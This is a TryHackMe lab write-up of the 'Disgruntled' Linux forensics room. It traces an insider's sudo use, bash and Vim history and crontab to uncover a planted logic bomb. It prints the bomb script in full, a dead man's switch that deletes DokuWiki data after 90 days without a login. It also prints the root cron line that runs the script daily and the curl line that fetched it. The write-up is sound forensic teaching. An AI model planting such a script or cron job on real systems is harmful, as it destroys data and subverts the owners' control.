# Disgruntled

**Category:** TryHackMe
**Difficulty:** Easy
**Date:** 2026-12-03
**Tags:** linux-forensics, dfir, auth-log, journalctl, bash-history, viminfo, cron, logic-bomb

Room: https://tryhackme.com/room/disgruntled

## Overview

An IT employee at a client company was arrested for running a phishing operation on the side. Before he left, he had root on one of the company's Linux servers. The job is to work out what he did with that access and whether anything is waiting to go off.

It's a short investigation built on the same artifacts as [Linux Forensics](../linux-forensics/README.md): `sudo` logs, bash history, Vim history, file timestamps, and cron. Following them in order uncovers a **logic bomb**, a script set to destroy data if its owner stops logging in.

## Where Each Command Shows Up

The challenge in this room is that the same activity is recorded in several places, and each one records something different:

| Artifact | What it records | What it misses |
|---|---|---|
| `/var/log/auth.log` (and rotated `auth.log.1`, …) | Every `sudo` command with a timestamp, the user, the working directory (`PWD`), and the **full path** of the program (`COMMAND=/usr/bin/apt …`) | Commands run without `sudo` |
| `journalctl /usr/bin/sudo` | The same `sudo` events from the systemd journal, grouped by boot | Older boots, if the journal isn't kept permanently |
| `~/.bash_history` | Everything the user typed, `sudo` or not, exactly as typed | Timestamps, working directory, full program paths; the user can also delete it |
| `~/.viminfo` | Vim's own history: commands like `:saveas`, plus recently edited files with timestamps | Anything done outside Vim |

So `auth.log` answers "when, and exactly what ran as root", `.bash_history` answers "what did this user type", and `.viminfo` shows what happened *inside* the editor.

## Task 3: Nothing Suspicious... So Far

### Q: The user installed a package using elevated privileges. What was the full command?

A good place to start is every command run through `sudo`:

```bash
sudo journalctl /usr/bin/sudo
```

Most of the activity comes from a user named `cybert`: setting up DokuWiki, configuring Apache, creating a user, and editing the sudoers file.

![sudo history from journalctl](images/01-journalctl-sudo.png)

The journal didn't show the install itself, though. `cybert`'s bash history shows that `sudo apt install dokuwiki` was typed, but not the full command as it actually ran.

![cybert's bash history](images/02-cybert-bash-history.png)

> My first grep failed because I piped into a pattern instead of into `grep`: `... | grep "cybert" | "wget|curl|apt"`. For an "or" pattern it needs to be `grep -E "wget|curl|apt"`.

The current `auth.log` only covered my own session on the VM. The answer was in the **rotated** log. Linux rotates logs on a schedule: the current one is `auth.log`, the previous one becomes `auth.log.1`, and older ones get compressed (`auth.log.2.gz`, …). Always check all of them:

```bash
cat /var/log/auth.log.1 | grep install
```

![The current auth.log only has my session](images/03-auth-log.png)
![The install in auth.log.1](images/04-auth-log1-install.png)

`auth.log` records the absolute path of the program, which is why the expected answer is longer than what was typed.

**Answer: `/usr/bin/apt install dokuwiki`**

### Q: What was the working directory when that command ran?

It's on the same `auth.log.1` line.

**Answer: `/home/cybert`**

## Task 4: Let's See If You Did Anything Bad

`cybert` was only supposed to install a service, so anything after the install that has nothing to do with DokuWiki is suspicious.

### Q: Which user was created after the package was installed?

In the bash history, right after the Apache setup, he runs `sudo adduser it-admin`, then `sudo visudo`, then switches to the new account.

![Full bash history with adduser and visudo](images/05-cybert-bash-history-full.png)

**Answer: `it-admin`**

### Q: A user was then given sudo privileges. When was the sudoers file updated?

`/etc/sudoers` confirms that `it-admin` now has full root access: `it-admin ALL=(ALL:ALL) ALL`.

![sudoers with it-admin](images/06-sudoers.png)

`stat` on the file and the log disagreed slightly, because the file's timestamp is when the edit was saved while the log records when `visudo` was launched. The question wants the log entry:

```bash
cat /var/log/auth.log.1 | grep visudo
```

![visudo in auth.log.1](images/07-auth-log1-visudo.png)

**Answer: `Dec 28 06:27:34`**

### Q: A script file was opened using `vi`. What is its name?

Grepping `auth.log.1` for `vi` finds `it-admin` running `sudo vi bomb.sh`. The new account is already being used.

![vi bomb.sh in auth.log.1](images/08-auth-log1-vi.png)

**Answer: `bomb.sh`**

## Task 5: Bomb Has Been Planted. But When and Where?

### Q: What command created `bomb.sh`?

`auth.log` only shows the `sudo` command that *opened* the file. The download didn't use `sudo`, so it's only in `it-admin`'s bash history: the script was downloaded with `curl` from another internal host.

```bash
sudo cat /home/it-admin/.bash_history
```

![it-admin's bash history](images/09-it-admin-bash-history.png)

**Answer: `curl 10.10.158.38:8080/bomb.sh --output bomb.sh`**

### Q: The file was renamed and moved. What is its full path now?

The bash history only shows `rm bomb.sh`, which looks like a deletion. But before that, it was opened in Vim, and `.viminfo` records what happened inside the editor:

```bash
cat /home/it-admin/.viminfo
```

The command history shows `:saveas /bin/os-update.sh`. He saved a copy into `/bin` with a harmless-looking name, then deleted the original.

![viminfo showing saveas](images/10-it-admin-viminfo.png)

**Answer: `/bin/os-update.sh`**

### Q: When was that file last modified?

The trap here is that `ls -l` shows the **year instead of the time** for files older than six months, so `ls -lt` only gives `Dec 28 2022`:

![ls -lt shows only the date](images/13-os-update-ls-lt.png)

`--full-time` prints the full timestamp:

```bash
ls -al --full-time /bin | grep os-update
```

![Full timestamp for os-update.sh](images/11-os-update-full-time.png)

That gives `2022-12-28 06:29:43`. The answer format is `Month Day HH:MM`, colon included. Leaving the colon out cost me a couple of tries.

**Answer: `Dec 28 06:29`**

A nice cross-check: `.viminfo` stores Unix timestamps, and the `:saveas` entry is `1672208983`. `date -u -d @1672208983` gives 06:29:43 UTC on Dec 28 2022, which matches the file's modified time to the second.

### Q: What file gets created when the malicious script runs?

```bash
cat /bin/os-update.sh
```

![The logic bomb](images/14-os-update-script.png)

**Answer: `goodbye.txt`**

The script is a **dead man's switch**:

```bash
OUTPUT=`last -n 1 it-admin -s "-90days" | head -n 1`
if [ -z "$OUTPUT" ]; then
        rm -r /var/lib/dokuwiki
        echo -e "I TOLD YOU YOU'LL REGRET THIS!!! GOOD RIDDANCE!!! HAHAHAHA\n-mistermeist3r" > /goodbye.txt
fi
```

`last -s "-90days"` lists `it-admin`'s logins from the past 90 days. If the output is empty (`-z`), meaning nobody has logged in as `it-admin` for 90 days, the script deletes the DokuWiki data and leaves a taunting note. The comment "Changed from 30 days to 90 days" just shows he lengthened the waiting period at some point. As long as he kept logging in, nothing happened. Once he was arrested and stopped, the clock started.

## Task 6: Following the Fuse

### Q: At what time will the malicious file trigger?

A script needs something to run it. Scheduled jobs live in `/etc/crontab`:

```bash
cat /etc/crontab
```

The last line runs the bomb as root:

```
0 8     * * *   root    /bin/os-update.sh
```

![crontab](images/15-crontab.png)

The five fields are **minute, hour, day of month, month, day of week**. `0 8 * * *` means minute 0, hour 8, every day: 8:00 AM daily. [crontab.guru](https://crontab.guru) translates these if you aren't sure:

![crontab.guru](images/16-crontab-guru.png)

**Answer: `08:00 AM`**

## The Full Story

1. `cybert` installs DokuWiki with `sudo`, which is the legitimate job.
2. He creates `it-admin` and gives it full sudo rights with `visudo`.
3. As `it-admin`, he downloads `bomb.sh` from another host with `curl`.
4. He opens it in Vim, saves it as `/bin/os-update.sh`, and deletes the original.
5. He adds a root cron job that runs it every day at 8:00 AM.
6. If `it-admin` goes 90 days without logging in, the script deletes the DokuWiki data and leaves `/goodbye.txt`.

## Lessons Learned

- **Check rotated logs.** The install wasn't in `auth.log` at all, only in `auth.log.1`. Run `ls /var/log/auth.log*` first.
- **Each history source records something different.** `auth.log` gives exact `sudo` commands with times and paths, `.bash_history` gives everything typed but no times, and `.viminfo` gives what happened inside Vim. The `curl` was only in bash history, and the rename was only in `.viminfo`.
- **A deleted file isn't necessarily gone.** `rm bomb.sh` looked like cleanup, but Vim's `:saveas` had already made a copy somewhere else.
- **`ls -l` hides the time for older files.** Use `ls -l --full-time` or `stat` when the time matters.
- **`stat` shows two different change times.** *Modify* is when the file's contents last changed, and *Change* is when its metadata (permissions, owner, name) last changed.
- **Persistence often comes down to cron.** Once you find a malicious script, find what runs it, and check `/etc/crontab`, `/etc/cron.*`, and each user's crontab.
- **Answer formats matter.** Several of my wrong answers were right except for formatting, like a missing colon or the full path to `apt`.
